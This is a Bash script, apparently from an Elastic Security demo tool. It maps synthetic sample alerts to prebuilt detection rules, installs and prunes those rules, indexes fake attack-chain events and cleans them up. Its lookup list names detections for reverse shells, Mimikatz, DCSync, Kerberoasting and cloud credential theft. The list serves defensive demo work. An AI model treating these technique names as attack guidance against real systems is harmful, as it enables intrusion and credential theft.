sample-webshell-created|Unusual File Creation via Web Server|Web Shell
sample-webserver-shell|Child of Common Web Processes|Web Server Spawned
sample-suid-privesc|SUID|Setuid
sample-reverse-shell|Potential Reverse Shell
sample-kerberoasting|User account exposed to Kerberoasting|Kerberoasting
sample-psexec|PsExec
sample-dcsync|DCSync|Replication
sample-domain-admin-add|Privileged Group in Active Directory|Domain Admins
sample-invoke-mimikatz|Potential Invoke-Mimikatz PowerShell Script|Invoke-Mimikatz
sample-esxi-unsigned|ESXi Host Prepared for an Unsigned Install|ESXi
sample-malware-detected|Malware - Detected - Elastic Endgame|Malware - Detected
sample-ransomware-endgame|Ransomware - Detected - Elastic Endgame
sample-container-escape|Potential Docker Escape via Nsenter|Container Escape
sample-imds-credentials|Suspicious Instance Metadata Service (IMDS) API Command Line Execution|Instance Metadata
sample-cloudtrail-stopped|AWS CloudTrail Log Suspended|CloudTrail
sample-backup-vault-deleted|AWS Backup Vault Deleted or Vault Lock Removed|Backup Vault
sample-mshta-network|Mshta Making Network Connections|Mshta
sample-schtask-persistence|Scheduled Task Created by a Windows Script|Local Scheduled Task Creation
sample-uac-bypass|UAC Bypass via ICMLuaUtil Elevated COM Interface|UAC Bypass
sample-defender-exclusion|Windows Defender Exclusions Added via PowerShell|Defender Exclusions
sample-startup-persistence|Startup Folder Persistence via Unsigned Process|Startup Folder
sample-entra-bruteforce|Entra ID Sign-in Brute Force Attempted (Microsoft 365)|Entra ID Sign-in Brute Force
sample-impossible-travel|Microsoft Entra ID Impossible Travel Sign-in|Impossible Travel
sample-mfa-bypass|Entra ID Conditional Access MFA Bypass with Unusual User, Client and Source ASN|MFA Bypass
sample-inbox-forwarding|M365 Exchange Inbox Forwarding Rule Created|Inbox Forwarding Rule
sample-mailbox-delegation|M365 Exchange Mailbox High-Risk Permission Delegated|Mailbox High-Risk Permission
sample-docker-socket-enum|Docker Socket Enumeration
sample-privileged-container|Privileged Docker Container Creation|Privileged Container
sample-ssh-tunnel|Potential Linux Tunneling and/or Port Forwarding via SSH Option|Port Forwarding
sample-docker-socket-privesc|Potential Privilege Escalation through Writable Docker Socket|Docker Socket
sample-agent-killed|Unusual Kill Signal|Kill Command Execution
sample-iam-admin-grant|AWS IAM AdministratorAccess Policy Attached to User|AdministratorAccess
sample-extra-0|Unusual DNS Activity
sample-extra-1|Unusual DNS Request to Suspicious Top Level Domain
sample-extra-2|Local Scheduled Task Creation
sample-extra-3|Potential Linux Tunneling and/or Port Forwarding
sample-extra-4|Cron Job Created or Modified
sample-extra-5|Potential Internal Linux SSH Brute Force Detected'

# Prebuilt rules: the Kibana API can only install the whole package, so the script installs it when a needed rule is missing, looks up the rules
# matching the alerts and then removes all the other prebuilt rules (only the disabled ones: an enabled rule is never touched).
# Prints a JSON object keyed by the synthetic rule_id. Never fatal: on any problem the alerts keep their synthetic rule metadata.
_prebuilt_resolve() { # prints the JSON of the matches, sets PREBUILT_MISS
  local out='{}' key terms t q r
  PREBUILT_MISS=""
  while IFS='|' read -r key terms; do
    [ -n "$key" ] || continue
    r=""
    local IFS_SAVE="$IFS"; IFS='|'; set -- $terms; IFS="$IFS_SAVE"
    for t in "$@"; do
      q=$(jq -rn --arg t "$t" '"alert.attributes.params.immutable: true AND alert.attributes.name: \"\($t)\"" | @uri')
      kb GET "/api/detection_engine/rules/_find?per_page=30&sort_field=name&sort_order=asc&filter=$q"
      ok || continue
      r=$(printf '%s' "$BODY" | jq -c --arg t "$t" '(.data // []) as $d | (([$d[] | select((.name | ascii_downcase) == ($t | ascii_downcase))] + $d)[0]) // empty | {rule_id, uuid:.id, name, description, severity, risk_score, type, tags}')
      [ -n "$r" ] && break
    done
    if [ -n "$r" ]; then out=$(printf '%s' "$out" | jq -c --arg k "$key" --argjson r "$r" '. + {($k):$r}'); else PREBUILT_MISS="$PREBUILT_MISS $key"; fi
  done <<EOF
$PREBUILT_MAP
EOF
  printf '%s' "$out"
}

_prebuilt_rules() {
  local out miss_n rtmp; rtmp=$(mktemp); PREBUILT_MISS=""
  kb GET "/api/detection_engine/rules/prepackaged/_status"
  ok || { warn "Prebuilt rules status not available (HTTP $HTTP_STATUS): synthetic rule names kept." >&2; echo '{}'; return 0; }
  local installed_n not_installed_n
  installed_n=$(printf '%s' "$BODY" | jq '.rules_installed // 0'); not_installed_n=$(printf '%s' "$BODY" | jq '.rules_not_installed // 0')
  if [ "$installed_n" -gt 0 ]; then _prebuilt_resolve > "$rtmp"; out=$(cat "$rtmp"); else out='{}'; PREBUILT_MISS="all"; fi   # not in a $(...) subshell: PREBUILT_MISS must survive
  if [ -n "$PREBUILT_MISS" ] && { [ "$installed_n" -eq 0 ] || [ "$not_installed_n" -gt 0 ]; }; then
    log "Installing the Elastic prebuilt rules (the API installs the whole package, disabled; the unneeded ones are removed afterwards)" >&2
    kb PUT "/api/detection_engine/rules/prepackaged"
    ok || { warn "Prebuilt rules installation failed (HTTP $HTTP_STATUS): synthetic rule names kept." >&2; echo '{}'; return 0; }
    _prebuilt_resolve > "$rtmp"; out=$(cat "$rtmp")
  fi
  rm -f "$rtmp"
  miss_n=$(printf '%s\n' "$PREBUILT_MAP" | wc -l | tr -d ' ')
  log "Prebuilt rules matched: $(printf '%s' "$out" | jq 'length') of $miss_n" >&2
  [ -z "$PREBUILT_MISS" ] || warn "No prebuilt rule found for:$PREBUILT_MISS (synthetic rule kept)" >&2
  if [ "$KEEP_PREBUILT" != yes ] && [ "$(printf '%s' "$out" | jq 'length')" -gt 0 ]; then
    local keep q
    keep=$(printf '%s' "$out" | jq -r '[.[].rule_id] | unique | map("\"" + . + "\"") | join(" OR ")')
    q="alert.attributes.params.immutable: true AND alert.attributes.enabled: false AND NOT alert.attributes.params.ruleId: ($keep)"
    kb POST "/api/detection_engine/rules/_bulk_action" "$(jq -nc --arg q "$q" '{action:"delete", query:$q}')"
    if ok; then log "Removed the prebuilt rules that are not needed: $(printf '%s' "$BODY" | jq -r '.attributes.summary.succeeded // .summary.succeeded // "?"') (kept: $(printf '%s' "$out" | jq '[.[].rule_id]|unique|length'); use --keep-prebuilt to keep them all)" >&2
    else warn "Could not remove the unneeded prebuilt rules (HTTP $HTTP_STATUS): $(printf '%s' "$BODY" | head -c 200)" >&2; fi
  fi
  printf '%s' "$out"
}

security_data() {
  local MODE=generate NALERTS=0 ASET= CHAINS=ransomware PREBUILT=yes KEEP_PREBUILT=no
  while [ $# -gt 0 ]; do case "$1" in
    --cleanup) MODE=cleanup ;; --no-prebuilt) PREBUILT=no ;; --keep-prebuilt) KEEP_PREBUILT=yes ;;
    --noise-alerts) shift; NALERTS="${1:-}"; ASET=1 ;; --noise-alerts=*) NALERTS="${1#--noise-alerts=}"; ASET=1 ;;
    --chains) shift; CHAINS="${1:-}" ;; --chains=*) CHAINS="${1#--chains=}" ;;
    *) die "Usage: ./demo.sh security data [--chains ransomware,exfil,bruteforce,webshell,adattack,critical,cloudbreach,phishing,identity,pivot|all] [--noise-alerts N] [--no-prebuilt] [--keep-prebuilt] | --cleanup" ;; esac; shift; done
  case "$NALERTS" in ''|*[!0-9]*) die "--noise-alerts needs a number (1 or more)" ;; esac
  [ "$NALERTS" -ge 1 ] || [ -z "$ASET" ] || die "--noise-alerts needs a number (1 or more)"
  [ "$CHAINS" = all ] && CHAINS="ransomware,exfil,bruteforce,webshell,adattack,critical,cloudbreach,phishing,identity,pivot"
  local c; for c in $(printf '%s' "$CHAINS" | tr ',' ' '); do
    case "$c" in ransomware|exfil|bruteforce|webshell|adattack|critical|cloudbreach|phishing|identity|pivot) ;; *) die "Unknown chain '$c': use ransomware, exfil, bruteforce, webshell, adattack, critical, cloudbreach, phishing, identity, pivot or all" ;; esac
  done
  [ -n "$CHAINS" ] || die "--chains needs at least one chain"
  local SPACE="${KIBANA_SPACE:-default}"
  local ALERTS_INDEX=".alerts-security.alerts-${SPACE}"

  if [ "$MODE" = cleanup ]; then
    log "Removing the attack events and alerts"
    es POST "/${SAMPLE_INDICES}/_delete_by_query?ignore_unavailable=true&conflicts=proceed&refresh=true" \
      "{\"query\":{\"bool\":{\"should\":[{\"term\":{\"tags\":\"$SAMPLE_MARKER\"}},{\"terms\":{\"host.name\":$(printf '%s' "$SAMPLE_HOSTS" | jq -Rc 'split(" ")')}}],\"minimum_should_match\":1}}}"
    ok && log " events deleted: $(printf '%s' "$BODY" | jq '.deleted // 0')" || warn "events cleanup -> HTTP $HTTP_STATUS"
    es POST "/${ALERTS_INDEX}/_delete_by_query?ignore_unavailable=true&conflicts=proceed&refresh=true" \
      '{"query":{"term":{"kibana.alert.rule.tags":"Sample Data"}}}'
    ok && log " alerts deleted: $(printf '%s' "$BODY" | jq '.deleted // 0')" || warn "alerts cleanup -> HTTP $HTTP_STATUS"
    return 0
  fi

  es GET "/_alias/${ALERTS_INDEX}"
  if ! ok; then
    # The alerts index of a space is created only when a rule runs there: run a temporary rule that never matches
    log "Creating the alerts index for space $SPACE (temporary rule)"
    kb POST "/api/detection_engine/index"
    kb DELETE "/api/detection_engine/rules?rule_id=wf-sec-init-alerts-index"
    kb POST "/api/detection_engine/rules" '{"rule_id":"wf-sec-init-alerts-index","name":"wf-sec init alerts index (temporary)","description":"Creates the alerts index of this space; deleted right after","type":"query","query":"event.dataset:wf-sec-never-matches","language":"kuery","index":["wf-sec-threat-intel"],"risk_score":1,"severity":"low","interval":"1m","from":"now-2m","enabled":true,"tags":["wf-sec"]}'
    local i; for i in 1 2 3 4 5 6 7 8 9 10 11 12; do es GET "/_alias/${ALERTS_INDEX}"; ok && break; sleep 5; done
    kb DELETE "/api/detection_engine/rules?rule_id=wf-sec-init-alerts-index"
    es GET "/_alias/${ALERTS_INDEX}"
    ok || die "Index $ALERTS_INDEX not found. Open Security > Alerts in the '$SPACE' space (or create and enable a rule) and run again."
  fi

  es GET "/"; must "Elasticsearch unreachable"
  local ver ecs; ver=$(printf '%s' "$BODY" | jq -r '.version.number'); ecs="$(printf '%s' "$ver" | cut -d. -f1,2).0"

  log "Attack chains: $CHAINS; all the chain alerts${ASET:+ plus $NALERTS unrelated background alerts}"
  local RULES='{}'; [ "$PREBUILT" = yes ] && RULES=$(_prebuilt_rules)
  local tmp; tmp=$(mktemp)
  jq -nc --argjson rules "$RULES" --arg space "$SPACE" --arg ecs "$ecs" --arg ver "$ver" --arg marker "$SAMPLE_MARKER" --arg chains "$CHAINS" --arg aidx "$ALERTS_INDEX" --argjson nalerts "$NALERTS" \
    "$(_sample_jq)" > "$tmp" || { rm -f "$tmp"; die "Could not build the sample data"; }
  es_bulk "/_bulk?refresh=wait_for" "$tmp"; rm -f "$tmp"; must "bulk sample data"; bulk_ok
  log "Indexed $(printf '%s' "$BODY" | jq '.items|length') documents"

  local h; for h in $(printf '%s' "$CHAINS" | sed 's/ransomware/app-staging-03/; s/exfil/fin-db-01/; s/bruteforce/web-02/; s/webshell/dmz-web-05/; s/adattack/ws-eng-12/; s/critical/adm-ws-03/; s/cloudbreach/k8s-node-03/; s/phishing/fin-laptop-12/; s/identity/entra-sync-01/; s/pivot/bastion-01/' | tr ',' ' '); do
    es POST "/${ALERTS_INDEX}/_count" "{\"query\":{\"term\":{\"host.name\":\"$h\"}}}"
    ok && log "Alerts on host $h (attack group): $(printf '%s' "$BODY" | jq '.count')"
  done
  echo
  log "Security > Alerts: $KIBANA_URL$KB_PREFIX/app/security/alerts"
  todo "Next: Security > Attack Discovery > run Attack Discovery by hand (it should group the alerts of each chain; check the attack hosts above), then on the attack run Take action > Run workflow -> Attack Analyzer. Cleanup: ./demo.sh security cleanup"
}

# ---------------------------------------------------------------- cleanup
security_cleanup() {
  [ $# -eq 0 ] || die "cleanup takes no options: it removes everything"
  log "wf-sec"
  del "agent wf-sec-hunter" "/api/agent_builder/agents/wf-sec-hunter"
  for t in wf-sec-esql-enrich-indicator wf-sec-aitool-open-case wf-sec-aitool-isolate-host; do del "tool $t" "/api/agent_builder/tools/$t"; done
  del_workflows wf-sec-attack-analyzer wf-sec-aitool-open-case wf-sec-aitool-isolate-host wf-sec-aitool-isolate-approval
  del_workflows wf-sec-attack-confirm   # old name of wf-sec-attack-analyzer: removes leftovers of earlier setups
  del_cases wf-sec
  es DELETE "/wf-sec-threat-intel?ignore_unavailable=true"; log " index wf-sec-threat-intel -> HTTP $HTTP_STATUS"
  security_data --cleanup
  log "Cleanup complete"
}

security_main() {
  local cmd="$1"; shift
  case "$cmd" in
    setup)   security_setup ;;
    data)    security_data "$@" ;;
    cleanup) security_cleanup "$@" ;;
    *) die "Usage: ./demo.sh security [setup|data [--chains ...] [--noise-alerts N] [--no-prebuilt] [--keep-prebuilt] [--cleanup]|cleanup]" ;;
  esac
}
